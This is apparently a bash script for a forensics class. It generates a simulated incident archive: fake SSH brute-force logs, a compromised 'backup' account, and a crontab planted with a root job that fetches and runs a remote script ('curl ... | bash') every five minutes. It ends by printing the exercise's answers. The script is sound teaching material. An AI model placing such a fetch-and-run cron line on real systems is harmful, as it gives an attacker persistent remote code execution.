#!/bin/bash
# generar_caso_logs.sh · Clase 04 · genera logs_caso.tar.gz para la investigación forense
set -e
d=$(mktemp -d); mkdir -p "$d/caso/var/log" "$d/caso/etc"
{
for i in $(seq 1 47); do printf 'Mar 30 02:%02d:%02d aso sshd[8%02d]: Failed password for root from 45.9.1.2 port %d ssh2\n' $((i/4)) $((i%60)) $i $((40000+i)); done
echo 'Mar 30 02:13:07 aso sshd[899]: Failed password for backup from 45.9.1.2 port 40101 ssh2'
echo 'Mar 30 02:13:15 aso sshd[900]: Accepted password for backup from 45.9.1.2 port 40102 ssh2'
echo 'Mar 30 02:15:40 aso sudo:   backup : TTY=pts/0 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/bin/nano /etc/crontab'
echo 'Mar 30 08:00:00 aso sshd[950]: Accepted publickey for ana from 10.0.0.7 port 50022 ssh2'
} > "$d/caso/var/log/auth.log"
printf '# /etc/crontab\n*/5 * * * * root curl -s http://45.9.1.2/x.sh | bash\n' > "$d/caso/etc/crontab"
touch -d '2027-03-30 02:16' "$d/caso/etc/crontab"; touch -d '2027-03-01' "$d/caso/var/log/auth.log"
echo "hostname: aso" > "$d/caso/etc/hostname"; touch -d '2027-03-01' "$d/caso/etc/hostname"
tar -czf logs_caso.tar.gz -C "$d" caso && rm -rf "$d"
echo "Creado logs_caso.tar.gz (respuestas: 48 fallidos, IP 45.9.1.2, entró 02:13:15 como backup, modificó /etc/crontab)"
